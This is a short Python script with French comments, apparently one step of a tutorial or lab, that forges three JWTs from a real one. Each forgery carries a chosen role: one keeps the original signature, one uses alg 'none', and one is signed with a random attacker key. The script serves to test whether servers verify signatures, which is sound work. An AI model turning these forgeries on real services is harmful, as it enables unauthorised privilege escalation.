"""Étape 3 : fabrique trois jetons falsifiés à partir d'un vrai jeton (comme on le ferait sur jwt.io).

Usage : python scripts/forge_tokens.py <jeton> <rôle visé>
Affiche trois lignes « nom jeton » :
  role-modifie   la charge utile d'origine avec le rôle changé à la main, la signature d'origine gardée ;
  sans-signature en-tête {"alg":"none"}, rôle changé, signature vide ;
  autre-cle      rôle changé, signé correctement en HS256... mais avec une clé qui n'est pas celle du serveur.
Seulement la bibliothèque standard : rien à installer.
"""
import base64
import hashlib
import hmac
import json
import secrets
import sys


def b64url_decode(part: str) -> bytes:
    return base64.urlsafe_b64decode(part + "=" * (-len(part) % 4))


def b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def encode_json(value: dict) -> str:
    return b64url_encode(json.dumps(value, separators=(",", ":")).encode())


def main() -> None:
    token, wanted_role = sys.argv[1], sys.argv[2]
    header_b64, payload_b64, signature_b64 = token.split(".")
    payload = json.loads(b64url_decode(payload_b64))
    payload["role"] = wanted_role
    edited_payload = encode_json(payload)

    # 1. On change le rôle, on garde la signature calculée pour l'ancien contenu.
    print("role-modifie", f"{header_b64}.{edited_payload}.{signature_b64}")

    # 2. On annonce « pas de signature » et on n'en met pas.
    print("sans-signature", f"{encode_json({'alg': 'none', 'typ': 'JWT'})}.{edited_payload}.")

    # 3. On signe pour de vrai, mais avec notre propre clé (l'attaquant ne connaît pas celle du serveur).
    attacker_key = secrets.token_bytes(32)
    signing_input = f"{header_b64}.{edited_payload}".encode()
    signature = hmac.new(attacker_key, signing_input, hashlib.sha256).digest()
    print("autre-cle", f"{header_b64}.{edited_payload}.{b64url_encode(signature)}")


if __name__ == "__main__":
    main()
